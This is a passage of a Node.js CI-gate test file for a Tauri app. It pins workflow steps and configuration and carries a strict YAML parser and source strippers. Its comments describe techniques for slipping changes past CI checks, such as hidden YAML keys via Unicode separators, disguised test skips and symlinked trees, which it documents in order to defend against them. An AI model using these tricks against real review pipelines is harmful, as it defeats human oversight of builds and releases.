'use strict';
// Round-12 audit, CI gates batch
// (AUDIT-2026-12-23-round12-code.md, مهم 1-2, متوسط CI 3-6,
// بسائط CI): the configuration surface AROUND the round-11
// gates was still unpinned, so tool-directing files and
// step inputs could redirect check/build/sign silently
// while every gate stayed green. Each gate below pins the
// reviewed surface exactly and carries synthetic mutations
// proving it catches the change it exists for. Nothing
// here edits workflows/config; a legitimate change updates
// the pinned literal in the same change, after review.
//
// مهم 1. Repo-root / tool-directing files: .cargo/config
//    (.toml or extensionless, root or src-tauri),
//    rust-toolchain(.toml), .npmrc and kin, the WHOLE
//    package.json surface (a precheck/postcheck script runs
//    with `npm run check`; only scripts.check was read),
//    and the WHOLE Cargo.toml ([patch.crates-io], tauri
//    features such as devtools, [profile.*]).
// مهم 2. Every step's `with:` inputs in build.yml and
//    codeql.yml, pinned literally as part of the whole
//    step (checkout repository/ref, CodeQL upload: never,
//    artifact names/paths, tauri-action args).
// CI 3. `run:` commands of build/sign/publish/codeql
//    pinned literally, same whole-step pin (an echo of the
//    signing key or a curl in publish passed before).
// CI 4. Test-disabling equivalents inside the test files
//    themselves (skip/todo/only spellings, #[ignore]) and
//    per-file assertion/test floors, so deleting the
//    assertions while keeping test( cannot pass green.
// CI 5. Inline-HTML gate that abrupt comment closings
//    (<!-->, <!--->, --!>) cannot defeat; the same fixed
//    stripper landed in tests/offline.test.js.
// CI 6. Tauri surface: tauri*.conf.json5 / any .json5,
//    Info.plist content pinned, entitlements.plist and
//    any other plist forbidden until reviewed.
// بسائط CI. FUNDING.yml/CODEOWNERS content, updater pubkey
//    literal, timeout-minutes/retention-days values,
//    .gitignore patterns for key names outside the old
//    patterns (prod.env, signing-key.txt), backup-message
//    direction in all six languages, release-assets exact
//    set after collect, dependabot compared canonically
//    (key order no longer false-positives), fixtures
//    content pinned by hash.
//
// Parsing uses the same strict YAML-subset parser as
// round11-ci.test.js, copied verbatim below (test files do
// not export helpers; keep the copies in sync). It fails
// closed on spellings outside the subset. Pinned literals
// were generated from the reviewed files, not transcribed.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const crypto = require('node:crypto');

const root = path.join(__dirname, '..');
const read = (rel) => fs.readFileSync(path.join(root, rel), 'utf8');

// ------------------------------------------------------------------
// Strict YAML-subset parser (verbatim copy from round11-ci.test.js;
// keep in sync — see header)
// ------------------------------------------------------------------

function stripComment(content) {
  let inSingle = false;
  let inDouble = false;
  for (let i = 0; i < content.length; i++) {
    const c = content[i];
    if (inSingle) {
      if (c === "'") {
        if (content[i + 1] === "'") i++;
        else inSingle = false;
      }
    } else if (inDouble) {
      if (c === '\\') i++;
      else if (c === '"') inDouble = false;
    } else if (c === "'") inSingle = true;
    else if (c === '"') inDouble = true;
    else if (c === '#' && (i === 0 || content[i - 1] === ' ')) {
      return content.slice(0, i).replace(/\s+$/, '');
    }
  }
  if (inSingle || inDouble) throw new Error('unterminated quote: ' + content);
  return content.replace(/\s+$/, '');
}

function parseYaml(text, label) {
  // Round-25 متوسط 2: YAML line breaks this subset
  // parser does not split on. Real YAML ends a comment
  // at NEL (U+0085), LS (U+2028), PS (U+2029) and a
  // lone CR, so "# note<LS>continue-on-error: true"
  // hid a live key from every workflow gate while a
  // spec parser read it on the step (PyYAML-verified
  // in the round-25 CI front); FF/VT are rejected by
  // real YAML outright. Same fail-closed philosophy
  // as folded scalars: any of those characters, and
  // any CR not part of CRLF, anywhere in the text
  // (comment, scalar, block scalar) refuses the
  // document instead of reading a different one than
  // GitHub/Dependabot would. Plain CRLF stays clean.
  // Round-27 riding hardening: the remaining control
  // characters ride the same refusal. PyYAML rejects
  // every C0 control except tab/LF/CR, DEL (U+007F)
  // and every C1 control except NEL as an
  // "unacceptable character" (NEL itself is the
  // line break above), so U+0001/U+001C/U+007F/
  // U+009F in a comment passed this parser silently
  // while GitHub would refuse the document loudly —
  // no live key, but the gate must not call clean
  // what the real parser rejects. The one regex
  // below is the whole set: C0 minus tab/LF/CR
  // (FF/VT included), DEL and C1 (NEL included),
  // plus LS/PS; tab, LF and CRLF stay clean.
  // Round-28 riding hardening: the noncharacters
  // U+FFFE/U+FFFF ride the same refusal — outside
  // YAML 1.2's printable set (#xE000-#xFFFD is its
  // top range), PyYAML rejects both as an
  // "unacceptable character" while this parser
  // passed them silently in a comment or a value.
  // No live key (GitHub refuses loudly), same
  // fail-closed philosophy; tab and CRLF stay clean.
  // Keep the copies in round6/10/11 in sync.
  if (/[\u0000-\u0008\u000b\u000c\u000e-\u001f\u007f-\u009f\u2028\u2029\ufffe\uffff]/
        .test(text) ||
      /\r(?!\n)/.test(text)) {
    throw new Error(label + ': non-LF/CRLF line-break ' +
      'or control character (NEL/LS/PS, a C0 control ' +
      'other than tab/LF/CR, DEL, a C1 control, ' +
      'U+FFFE/U+FFFF, or lone CR) is outside the ' +
      'supported subset');
  }
  const raw = text.split(/\r?\n/);
  let pos = 0; // index into raw lines

  function fail(msg, lineNo) {
    throw new Error(label + ':' + (lineNo || pos + 1) + ' ' + msg);
  }

  // Next logical (non-blank, non-comment) line without consuming it.
  function peek() {
    for (let i = pos; i < raw.length; i++) {
      const line = raw[i];
      if (/^\s*$/.test(line)) continue;
      const indentMatch = line.match(/^[ ]*/)[0];
      if (line[indentMatch.length] === '\t') fail('tab indentation is not allowed', i + 1);
      const content = stripComment(line.slice(indentMatch.length));
      if (content === '') continue;
      return { indent: indentMatch.length, content, lineNo: i + 1, index: i };
    }
    return null;
  }

  function consume(entry) {
    pos = entry.index + 1;
  }

  const KEY_RE = /^([A-Za-z0-9_.-]+):(?:[ ]+(.*))?$/;
  function splitKey(content) {
    const m = content.match(KEY_RE);
    if (!m) return null;
    return { key: m[1], value: m[2] === undefined ? '' : m[2] };
  }

  function parseScalar(s, lineNo) {
    s = s.trim();
    if (s === '') fail('empty scalar', lineNo);
    if (/^[*&!%@`]/.test(s)) fail('anchors/aliases/tags are outside the supported subset: ' + s, lineNo);
    if (s.startsWith('[')) {
      if (!s.endsWith(']')) fail('unterminated flow sequence: ' + s, lineNo);
      const inner = s.slice(1, -1).trim();
      if (inner === '') return [];
      return splitFlow(inner, lineNo).map((part) => parseScalar(part, lineNo));
    }
    if (s.startsWith('{')) {
      if (!s.endsWith('}')) fail('unterminated flow mapping: ' + s, lineNo);
      const inner = s.slice(1, -1).trim();
      const obj = {};
      if (inner === '') return obj;
      for (const part of splitFlow(inner, lineNo)) {
        const kv = splitKey(part.trim());
        if (!kv || kv.value === '') fail('bad flow mapping entry: ' + part, lineNo);
        if (kv.key in obj) fail('duplicate key: ' + kv.key, lineNo);
        obj[kv.key] = parseScalar(kv.value, lineNo);
      }
      return obj;
    }
    if (s.startsWith("'")) {
      if (s.length < 2 || !s.endsWith("'")) fail('unterminated single-quoted scalar: ' + s, lineNo);
      return s.slice(1, -1).replace(/''/g, "'");
    }
    if (s.startsWith('"')) {
      try {
        return JSON.parse(s);
      } catch {
        fail('bad double-quoted scalar: ' + s, lineNo);
      }
    }
    if (s === 'true') return true;
    if (s === 'false') return false;
    if (s === 'null' || s === '~') return null;
    if (/^-?\d+$/.test(s)) return Number(s);
    if (/^-?\d+\.\d+$/.test(s)) return Number(s);
    return s;
  }

  function splitFlow(inner, lineNo) {
    const parts = [];
    let depth = 0;
    let inSingle = false;
    let inDouble = false;
    let start = 0;
    for (let i = 0; i < inner.length; i++) {
      const c = inner[i];
      if (inSingle) { if (c === "'") inSingle = false; }
      else if (inDouble) { if (c === '\\') i++; else if (c === '"') inDouble = false; }
      else if (c === "'") inSingle = true;
      else if (c === '"') inDouble = true;
      else if (c === '[' || c === '{') depth++;
      else if (c === ']' || c === '}') depth--;
      else if (c === ',' && depth === 0) {
        parts.push(inner.slice(start, i));
        start = i + 1;
      }
    }
    if (inSingle || inDouble || depth !== 0) fail('unbalanced flow value: ' + inner, lineNo);
    parts.push(inner.slice(start));
    return parts;
  }

  // Block scalar (|, |- only): raw lines indented deeper than the
  // owning key. Content is taken verbatim (comments and # included).
  // Folded scalars (>, >-, >+) are rejected fail-closed (round 16):
  // real YAML folding turns blank lines into newlines and keeps
  // deeper-indented lines unfolded, which this subset parser does
  // not reproduce — a folded run: could read as the pinned text
  // here while GitHub executes different lines. No workflow uses
  // folding; a legitimate need implements true folding first.
  // Round-20 بسيط: keep-trailing |+ is rejected the same way —
  // real YAML keeps every trailing blank line while this parser
  // read |+ as | (one newline), so an upload path: could reach
  // upload-artifact with text the pin never saw. Equivalent
  // numeric spellings (014, 30.0, 05) carry no meaning
  // difference at GitHub/Dependabot and stay accepted.
  function parseBlockScalar(style, keyIndent, lineNo) {
    if (style.startsWith('>')) {
      fail('folded block scalars are outside the supported subset: ' + style, lineNo);
    }
    if (style === '|+') {
      fail('keep-trailing block scalars (|+) are outside the supported subset: ' + style, lineNo);
    }
    let blockIndent = null;
    const lines = [];
    while (pos < raw.length) {
      const line = raw[pos];
      if (/^\s*$/.test(line)) {
        // Blank line: belongs to the block only if a deeper line follows.
        let j = pos + 1;
        while (j < raw.length && /^\s*$/.test(raw[j])) j++;
        if (j >= raw.length) { pos = j; break; }
        const nextIndent = raw[j].match(/^[ ]*/)[0].length;
        if (blockIndent === null || nextIndent < blockIndent) break;
        lines.push('');
        pos++;
        continue;
      }
      const indent = line.match(/^[ ]*/)[0].length;
      if (blockIndent === null) {
        if (indent <= keyIndent) fail('block scalar content must be indented deeper than its key', lineNo);
        blockIndent = indent;
      }
      if (indent < blockIndent) break;
      lines.push(line.slice(blockIndent));
      pos++;
    }
    if (blockIndent === null) fail('empty block scalar', lineNo);
    let body = lines.join('\n');
    if (!style.endsWith('-')) body += '\n';
    return body;
  }

  function parseNode(minIndent) {
    const entry = peek();
    if (!entry || entry.indent < minIndent) return null;
    if (entry.content === '-' || entry.content.startsWith('- ')) {
      return parseSeq(entry.indent);
    }
    if (splitKey(entry.content)) return parseMap(entry.indent, null);
    consume(entry);
    return parseScalar(entry.content, entry.lineNo);
  }

  // firstEntry: {content, lineNo} already consumed from a "- key: v"
  // sequence item; the map's virtual indent is seqIndent + 2.
  function parseMap(indent, firstEntry) {
    const obj = {};
    let pending = firstEntry;
    for (;;) {
      let entry;
      if (pending) {
        entry = { indent, content: pending.content, lineNo: pending.lineNo };
        pending = null;
      } else {
        const next = peek();
        if (!next || next.indent < indent) break;
        if (next.indent > indent) {
          fail('inconsistent indentation (expected ' + indent + ' spaces)', next.lineNo);
        }
        if (next.content === '-' || next.content.startsWith('- ')) break;
        entry = next;
        consume(entry);
      }
      const kv = splitKey(entry.content);
      if (!kv) fail('expected "key: value", got: ' + entry.content, entry.lineNo);
      if (kv.key in obj) fail('duplicate key: ' + kv.key, entry.lineNo);
      if (kv.value === '') {
        const next = peek();
        if (next && next.indent > indent) {
          obj[kv.key] = parseNode(indent + 1);
        } else if (next && next.indent === indent &&
                   (next.content === '-' || next.content.startsWith('- '))) {
          obj[kv.key] = parseSeq(indent);
        } else {
          obj[kv.key] = null;
        }
      } else if (/^[|>][+-]?$/.test(kv.value)) {
        obj[kv.key] = parseBlockScalar(kv.value, indent, entry.lineNo);
      } else {
        obj[kv.key] = parseScalar(kv.value, entry.lineNo);
      }
    }
    return obj;
  }

  function parseSeq(indent) {
    const items = [];
    for (;;) {
      const entry = peek();
      if (!entry || entry.indent !== indent) {
        if (entry && entry.indent > indent) {
          fail('inconsistent indentation in sequence', entry.lineNo);
        }
        break;
      }
      if (!(entry.content === '-' || entry.content.startsWith('- '))) break;
      consume(entry);
      const rest = entry.content === '-' ? '' : entry.content.slice(2);
      if (rest === '') {
        items.push(parseNode(indent + 1));
      } else if (splitKey(rest)) {
        items.push(parseMap(indent + 2, { content: rest, lineNo: entry.lineNo }));
      } else if (rest === '-' || rest.startsWith('- ')) {
        fail('nested inline sequences are outside the supported subset', entry.lineNo);
      } else {
        items.push(parseScalar(rest, entry.lineNo));
      }
    }
    return items;
  }

  const result = parseNode(0);
  const leftover = peek();
  if (leftover) fail('trailing content after document: ' + leftover.content, leftover.lineNo);
  return result;
}


const buildWf = parseYaml(read('.github/workflows/build.yml'), 'build.yml');
const codeqlWf = parseYaml(read('.github/workflows/codeql.yml'), 'codeql.yml');
const dependabot = parseYaml(read('.github/dependabot.yml'), 'dependabot.yml');
const tauriConf = JSON.parse(read('src-tauri/tauri.conf.json'));

// Recursive relative file list (posix separators), skipping
// build-output directories. Same walker shape as round 11.
// Round-14 متوسط CI 7: Dirent types come from lstat, so a
// symlink is marked as itself and never followed —
// src-tauri/permissions as a symlink to a planted tree
// used to read as one plain file and slip the ACL gates
// while tauri-build followed it. Only .git/node_modules
// may be symlinks; a symlinked build-output path
// (dist/target/gen/autogenerated/…) is flagged, not
// skipped, so tracked build output cannot hide behind a
// link either.
const WALK_SKIP = new Set([
  '.git', 'node_modules', 'dist', 'release-assets',
  'src-tauri/target', 'src-tauri/gen',
  'src-tauri/permissions/autogenerated'
]);
const SYMLINK_OK = new Set(['.git', 'node_modules']);
function walkRel(relDir, skipSet, base) {
  const out = [];
  const baseDir = base || root;
  const abs = relDir === '.' ? baseDir
    : path.join(baseDir, relDir);
  for (const entry of fs.readdirSync(abs, { withFileTypes: true })) {
    const rel = relDir === '.' ? entry.name : relDir + '/' + entry.name;
    if (entry.isSymbolicLink()) {
      if (!SYMLINK_OK.has(rel)) out.push(rel + ' [symlink]');
      continue;
    }
    if (skipSet && skipSet.has(rel)) continue;
    if (entry.isDirectory()) {
      out.push(rel + '/');
      out.push(...walkRel(rel, skipSet, baseDir));
    } else {
      out.push(rel);
    }
  }
  return out.sort();
}
const treeFiles = () =>
  walkRel('.', WALK_SKIP).filter((f) => !f.endsWith('/'));

// Canonical JSON: object key order ignored, array order kept.
// This is the dependabot-brittleness fix (بسائط CI): the
// round-11 gate compared JSON.stringify directly, so merely
// reordering keys in dependabot.yml failed it although the
// meaning was unchanged. Every deep pin below uses this.
function canonical(value) {
  if (Array.isArray(value)) {
    return '[' + value.map(canonical).join(',') + ']';
  }
  if (value && typeof value === 'object') {
    return '{' + Object.keys(value).sort().map((k) =>
      JSON.stringify(k) + ':' + canonical(value[k])).join(',') + '}';
  }
  return JSON.stringify(value);
}

function exactListProblems(label, actual, expected) {
  const a = [...actual].sort();
  const e = [...expected].sort();
  if (JSON.stringify(a) === JSON.stringify(e)) return [];
  return [label + ' must be exactly [' + e.join(', ') +
    '], found [' + a.join(', ') + '] — review the change ' +
    'in this gate before it lands'];
}

// Blank out JS strings, template-literal static text,
// comments and regex literals (replaced by spaces,
// newlines kept, offsets preserved) so pattern scans
// read code, not prose: a synthetic mutation string
// such as 'test.skip(' inside a gate must not flag
// the gate itself, and a regex literal containing a
// quote must not swallow the code after it.
// Round-32 متوسط 1: three lexical families blanked
// executed code whole and disabled tests green —
// a template interpolation (`x${test.skip(…)}y`,
// tagged and nested twins, assert/process/eval
// inside ${…}), division misread as a regex
// ({} / test.skip(…) / 2, x++ / … / 2, x-- kin),
// and a line comment ending at U+2028/U+2029/\r
// (// x<U+2028>test.skip(…)). The interpolation is
// code and stays visible between its ${ } delimiters
// exactly as the offline placeholderCode and the
// contracts scanJs keep it (its own strings,
// comments, regexes and nested template prose are
// blanked by the same scanner); regex-vs-division
// tracks the previous token with the brace kind
// (an object-literal } is a value, a block } ends a
// statement, a function/class expression body is a
// value while its declaration ends a statement, a
// postfix ++/-- is a value), and an ambiguous /
// that opens no closing regex before the line end
// is division, never blanked — fail closed. A line
// comment ends at every LineTerminator, and a
// string/regex literal likewise cannot cross one.
// Template prose, an escaped \${…}, regex prose, an
// ordinary division and a comment naming test.skip(
// before its U+2028 stay prose.
function stripJsNonCode(src) {
  const out = src.split('');
  const blank = (a, b) => {
    for (let k = a; k < b && k < out.length; k++) {
      if (out[k] !== '\n') out[k] = ' ';
    }
  };
  const LINE_END = new Set(['\n', '\r', '\u2028',
    '\u2029']);
  const REGEX_AFTER_WORD = new Set([
    'return', 'typeof', 'case', 'in', 'of', 'new',
    'delete', 'void', 'instanceof', 'yield', 'await',
    'else', 'do', 'throw'
  ]);
  // A code frame per interpolation level: its own
  // bracket stack (brace kinds for the division
  // reading), previous significant token, ternary
  // count at the frame level, and pending
  // function/class bodies whose { is still ahead.
  const newCode = (interp) => ({
    code: true, interp: Boolean(interp), brackets: [],
    prev: { regex: true, word: '', char: '',
      colon: '' },
    ternary: 0, pending: [], prevBeforeAsync: null
  });
  const stack = [newCode(false)];
  const setPrev = (frame, regex, word, char, colon) => {
    frame.prev = { regex, word: word || '',
      char: char || '', colon: colon || '' };
    if (word !== 'async') frame.prevBeforeAsync = null;
  };
  let i = 0;
  while (i < src.length) {
    const frame = stack[stack.length - 1];
    const c = src[i];
    const next = src[i + 1] || '';
    if (!frame.code) {
      // Template static text is prose.
      if (c === '\\') {
        blank(i, i + 2);
        i += 2;
      } else if (c === '`') {
        blank(i, i + 1);
        i++;
        stack.pop();
        const parent = stack[stack.length - 1];
        if (parent && parent.code) {
          setPrev(parent, false, '', '`');
        }
      } else if (c === '$' && next === '{') {
        // The delimiters stay visible so bracket
        // matching and member scans read the
        // interpolation as the code it is.
        stack.push(newCode(true));
        i += 2;
      } else {
        blank(i, i + 1);
        i++;
      }
      continue;
    }
    if (/\s/.test(c)) { i++; continue; }
    if (c === '/' && next === '/') {
      let j = i;
      while (j < src.length &&
          !LINE_END.has(src[j])) j++;
      blank(i, j);
      i = j;
      continue;
    }
    if (c === '/' && next === '*') {
      let j = src.indexOf('*/', i + 2);
      j = j === -1 ? src.length : j + 2;
      blank(i, j);
      i = j;
      continue;
    }
    if (c === "'" || c === '"') {
      let j = i + 1;
      while (j < src.length) {
        if (src[j] === '\\') { j += 2; continue; }
        if (src[j] === c) { j++; break; }
        if (LINE_END.has(src[j])) break;
        j++;
      }
      blank(i, j);
      i = j;
      setPrev(frame, false, '', c);
      continue;
    }
    if (c === '`') {
      blank(i, i + 1);
      i++;
      stack.push({ code: false });
      continue;
    }
    if (c === '/') {
      if (frame.prev.regex) {
        // A regex literal only when a closing slash
        // outside a character class ends it before
        // the line does; otherwise this / divides
        // (or the code is invalid) and stays visible.
        let j = i + 1;
        let inClass = false;
        let classFirst = false;
        let closed = false;
        while (j < src.length &&
            !LINE_END.has(src[j])) {
          const ch = src[j];
          if (ch === '\\') {
            classFirst = false;
            j += 2;
            continue;
          }
          if (inClass) {
            if (ch === ']' && !classFirst) {
              inClass = false;
            }
            classFirst = false;
            j++;
            continue;
          }
          if (ch === '[') {
            inClass = true;
            classFirst = true;
            j++;
            if (src[j] === '^') j++;
            continue;
          }
          if (ch === '/') { closed = true; j++; break; }
          j++;
        }
        if (closed) {
          while (j < src.length &&
              /[A-Za-z]/.test(src[j])) j++;
          blank(i, j);
          i = j;
          setPrev(frame, false, '', '/');
          continue;
        }
      }
      // Division (or /=): an operand follows.
      i += next === '=' ? 2 : 1;
      setPrev(frame, true, '', '/');
      continue;
    }
    if (/[A-Za-z_$]/.test(c) ||
        (c > '\u007f' && !LINE_END.has(c))) {
      let j = i;
      while (j < src.length &&
          (/[\w$]/.test(src[j]) ||
           src[j] > '\u007f')) j++;
      const word = src.slice(i, j);
      const before = frame.prev;
      const property = before.char === '.' ||
        before.char === '?.';
      if (!property &&
          (word === 'function' || word === 'class')) {
        // A method/key named function/class
        // ({function(){}}, {class: 1}, get class(){})
        // opens no body of its own; the real keyword
        // does, as a declaration in statement
        // position and as a value elsewhere
        // (x = function(){} / 2 divides, function
        // f(){} /re/ starts a statement).
        let k = j;
        while (k < src.length && /\s/.test(src[k])) k++;
        const topBracket =
          frame.brackets[frame.brackets.length - 1];
        const methodName =
          (before.char === '{' || before.char === ',') &&
          topBracket &&
          (topBracket.kind === 'object' ||
           topBracket.kind === 'value') &&
          src[k] === '(';
        const keyName = src[k] === ':' &&
          !(before.char === ':' &&
            before.colon === 'value');
        if (!methodName && !keyName &&
            before.word !== 'get' &&
            before.word !== 'set') {
          const basis = before.word === 'async' &&
              frame.prevBeforeAsync
            ? frame.prevBeforeAsync : before;
          const declaration = basis.char === '' ||
            basis.char === ';' || basis.char === '{' ||
            basis.char === '}' ||
            basis.word === 'export' ||
            basis.word === 'default';
          frame.pending.push({ kind: word,
            expr: !declaration,
            depth: frame.brackets.length,
            stage: word === 'function'
              ? 'params' : 'heritage' });
        }
      }
      if (word === 'async' && !property) {
        frame.prevBeforeAsync = before;
      }
      i = j;
      setPrev(frame,
        !property && REGEX_AFTER_WORD.has(word),
        word, '');
      if (word === 'async' && !property) {
        frame.prevBeforeAsync = before;
      }
      continue;
    }
    if (/[0-9]/.test(c) ||
        (c === '.' && /[0-9]/.test(next))) {
      let j = i;
      while (j < src.length &&
          /[\w$.]/.test(src[j])) j++;
      i = j;
      setPrev(frame, false, '', '0');
      continue;
    }
    if (c === '#' && /[A-Za-z_$]/.test(next)) {
      let j = i + 1;
      while (j < src.length && /[\w$]/.test(src[j])) j++;
      i = j;
      setPrev(frame, false, '', '#');
      continue;
    }
    if (c === '(' || c === '[') {
      const pending =
        frame.pending[frame.pending.length - 1];
      if (c === '(' && pending &&
          pending.kind === 'function' &&
          pending.stage === 'params' &&
          frame.brackets.length === pending.depth) {
        pending.stage = 'inParams';
      }
      frame.brackets.push({ kind: c, ternary: 0 });
      i++;
      setPrev(frame, true, '', c);
      continue;
    }
    if (c === '{') {
      const pending =
        frame.pending[frame.pending.length - 1];
      let kind;
      if (pending &&
          frame.brackets.length === pending.depth &&
          (pending.kind === 'class' ||
           pending.stage === 'body')) {
        frame.pending.pop();
        kind = pending.expr ? 'value' : 'block';
      } else if (frame.prev.char === ':') {
        kind = frame.prev.colon === 'statement'
          ? 'block' : 'object';
      } else if (frame.prev.word) {
        kind = REGEX_AFTER_WORD.has(frame.prev.word)
          ? 'object' : 'block';
      } else if (frame.prev.regex &&
          !['', ';', '{', '}', '=>']
            .includes(frame.prev.char)) {
        kind = 'object';
      } else {
        kind = 'block';
      }
      frame.brackets.push({ kind, ternary: 0 });
      i++;
      setPrev(frame, true, '', '{');
      continue;
    }
    if (c === ')' || c === ']') {
      frame.brackets.pop();
      const pending =
        frame.pending[frame.pending.length - 1];
      if (pending && pending.kind === 'function' &&
          pending.stage === 'inParams' &&
          frame.brackets.length === pending.depth) {
        pending.stage = 'body';
      }
      i++;
      setPrev(frame, false, '', c);
      continue;
    }
    if (c === '}') {
      if (frame.interp &&
          frame.brackets.length === 0) {
        stack.pop();
        i++;
        continue;
      }
      const bracket = frame.brackets.pop();
      i++;
      if (bracket && (bracket.kind === 'object' ||
          bracket.kind === 'value')) {
        setPrev(frame, false, '', '}');
      } else {
        setPrev(frame, true, '', '}');
      }
      continue;
    }
    const op = ['>>>=', '...', '===', '!==', '>>>',
      '<<=', '>>=', '**=', '&&=', '||=', '??=', '=>',
      '==', '!=', '<=', '>=', '&&', '||', '??', '++',
      '--', '+=', '-=', '*=', '%=', '&=', '|=', '^=',
      '**', '<<', '>>'].find((candidate) =>
        src.startsWith(candidate, i)) ||
      (c === '?' && next === '.' &&
        !/[0-9]/.test(src[i + 2] || '') ? '?.' : c);
    i += op.length;
    if (op === '++' || op === '--') {
      // Postfix on a value (x++ / 2 divides);
      // prefix before its operand, after which no
      // regex can stand either.
      setPrev(frame, false, '', op);
    } else if (op === '.' || op === '?.') {
      setPrev(frame, false, '', op);
    } else if (op === '?') {
      const topBracket =
        frame.brackets[frame.brackets.length - 1];
      if (topBracket) topBracket.ternary++;
      else frame.ternary++;
      setPrev(frame, true, '', op);
    } else if (op === ':') {
      const topBracket =
        frame.brackets[frame.brackets.length - 1];
      let colon = 'statement';
      if (topBracket && topBracket.ternary > 0) {
        topBracket.ternary--;
        colon = 'value';
      } else if (!topBracket && frame.ternary > 0) {
        frame.ternary--;
        colon = 'value';
      } else if (topBracket &&
          topBracket.kind === 'object') {
        colon = 'value';
      }
      setPrev(frame, true, '', op, colon);
    } else {
      setPrev(frame, true, '', op);
    }
  }
  return out.join('');
}

// Same idea for Rust: blank strings (incl. raw strings),
// char literals and comments (block comments nest in Rust)
// so a #[ignore] mentioned in prose cannot false-positive,
// while a real attribute stays visible.
function stripRustNonCode(src) {
  const out = src.split('');
  const blank = (a, b) => {
    for (let k = a; k < b && k < out.length; k++) {
      if (out[k] !== '\n') out[k] = ' ';
    }
  };
  let i = 0;
  while (i < src.length) {
    const c = src[i];
    const next = src[i + 1] || '';
    if (c === '/' && next === '/') {
      let j = i;
      while (j < src.length && src[j] !== '\n') j++;
      blank(i, j);
      i = j;
    } else if (c === '/' && next === '*') {
      let depth = 1;
      let j = i + 2;
      while (j < src.length && depth > 0) {
        if (src[j] === '/' && src[j + 1] === '*') { depth++; j += 2; }
        else if (src[j] === '*' && src[j + 1] === '/') { depth--; j += 2; }
        else j++;
      }
      blank(i, j);
      i = j;
    } else if (c === 'r' && (next === '"' || next === '#')) {
      // Raw string r"..." / r#"..."# — but only when the r is
      // not part of an identifier.
      const before = i === 0 ? '' : src[i - 1];
      const m = /^r(#+)"/.exec(src.slice(i, i + 12)) ||
        (next === '"' ? { 1: '' } : null);
      if (m && !/[\w]/.test(before)) {
        const close = '"' + m[1];
        let j = src.indexOf(close, i + 2 + m[1].length);
        j = j === -1 ? src.length : j + close.length;
        blank(i, j);
        i = j;
      } else {
        i++;
      }
    } else if (c === '"') {
      let j = i + 1;
      while (j < src.length) {
        if (src[j] === '\\') { j += 2; continue; }
        if (src[j] === '"') { j++; break; }
        j++;
      }
      blank(i, j);
      i = j;
    } else if (c === "'") {
      // Char literal ('x', '\n', '\'') vs lifetime ('a, 'static):
      // a char literal closes within a few chars and a lifetime
      // is followed by an identifier character, not a quote.
      const m = /^'(\\.|[^'\\])'/.exec(src.slice(i, i + 8));
      if (m) {
        blank(i, i + m[0].length);
        i += m[0].length;
      } else {
        i++;
      }
    } else {
      i++;
    }
  }
  return out.join('');
}


const EXPECTED_BUILD_STEPS = {
  "check": [
    {
      "uses": "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
      "with": {
        "persist-credentials": false
      }
    },
    {
      "uses": "actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce",
      "if": "matrix.platform == 'ubuntu-latest'",
      "with": {
        "node-version": "24.22.1"
      }
    },
    {
      "name": "Frontend syntax + unit tests",
      "if": "matrix.platform == 'ubuntu-latest'",
      "run": "npm run check"
    },
    {
      "name": "Unit tests (node --test, independent step)",
      "if": "matrix.platform == 'ubuntu-latest'",
      "run": "node --test \"tests/*.test.js\""
    },
    {
      "name": "npm audit (non-blocking until first clean CI run)",
      "if": "matrix.platform == 'ubuntu-latest'",
      "continue-on-error": true,
      "run": "npm audit --audit-level=high"
    },
    {
      "name": "Tag matches app version (tag builds only)",
      "if": "matrix.platform == 'ubuntu-latest' && startsWith(github.ref, 'refs/tags/v')",
      "run": "version=\"$(node -p \"require('./src-tauri/tauri.conf.json').version\")\"\nif [ \"v$version\" != \"$GITHUB_REF_NAME\" ]; then\n  echo \"Tag $GITHUB_REF_NAME != app version v$version (tauri.conf.json)\"\n  exit 1\nfi\n"
    },
    {
      "name": "Install signer CLI only (from lockfile, no scripts)",
      "if": "matrix.platform == 'ubuntu-latest'",
      "run": "npm ci --no-audit --no-fund --ignore-scripts"
    },
    {
      "name": "Signer fixture (throwaway key, sign + verify)",
      "if": "matrix.platform == 'ubuntu-latest'",
      "run": "set -euo pipefail\ntmp=\"$(mktemp -d)\"\ntrap 'rm -rf \"$tmp\"' EXIT\nnpx --no-install tauri signer generate --ci --password fixture-password --write-keys \"$tmp/fixture.key\" >/dev/null\ntest -s \"$tmp/fixture.key\"\ntest -s \"$tmp/fixture.key.pub\"\nfor name in Meeqat_0.1.0_x64-setup.exe Meeqat_0.1.0_amd64.AppImage Meeqat.app.tar.gz; do\n  printf 'fixture artifact %s\\n' \"$name\" > \"$tmp/$name\"\n  TAURI_SIGNING_PRIVATE_KEY_PATH=\"$tmp/fixture.key\" TAURI_SIGNING_PRIVATE_KEY_PASSWORD=fixture-password npx --no-install tauri signer sign --app-version 0.1.0 \"$tmp/$name\"\n  test -s \"$tmp/$name.sig\"\ndone\nFIXTURE_DIR=\"$tmp\" node - <<'NODE'\n'use strict';\nconst fs = require('fs');\nconst path = require('path');\nconst crypto = require('crypto');\nconst dir = process.env.FIXTURE_DIR;\nfunction fail(msg) {\n  console.error('Signer fixture FAILED: ' + msg);\n  process.exit(1);\n}\nconst pkText = fs.readFileSync(\n  path.join(dir, 'fixture.key.pub'), 'utf8').trim();\nconst pkLines = Buffer.from(pkText, 'base64')\n  .toString('utf8').trim().split(/\\r?\\n/);\nif (pkLines.length !== 2 ||\n    !pkLines[0].startsWith('untrusted comment:')) {\n  fail('fixture pubkey is not a minisign public-key box');\n}\nconst pkRaw = Buffer.from(pkLines[1].trim(), 'base64');\nif (pkRaw.length !== 42 ||\n    pkRaw.subarray(0, 2).toString('ascii') !== 'Ed') {\n  fail('fixture pubkey body is not Ed || key_id[8] || key[32]');\n}\nconst keyId = pkRaw.subarray(2, 10);\nconst publicKey = crypto.createPublicKey({\n  key: Buffer.concat([\n    Buffer.from('302a300506032b6570032100', 'hex'),\n    pkRaw.subarray(10)]),\n  format: 'der',\n  type: 'spki'\n});\nfor (const name of [\n  'Meeqat_0.1.0_x64-setup.exe',\n  'Meeqat_0.1.0_amd64.AppImage',\n  'Meeqat.app.tar.gz'\n]) {\n  const sigText = Buffer.from(fs.readFileSync(\n    path.join(dir, name + '.sig'), 'utf8').trim(),\n    'base64').toString('utf8');\n  const lines = sigText.trim().split(/\\r?\\n/);\n  if (lines.length !== 4 ||\n      !lines[0].startsWith('untrusted comment:') ||\n      !lines[2].startsWith('trusted comment: ')) {\n    fail(name + '.sig is not a 4-line minisign 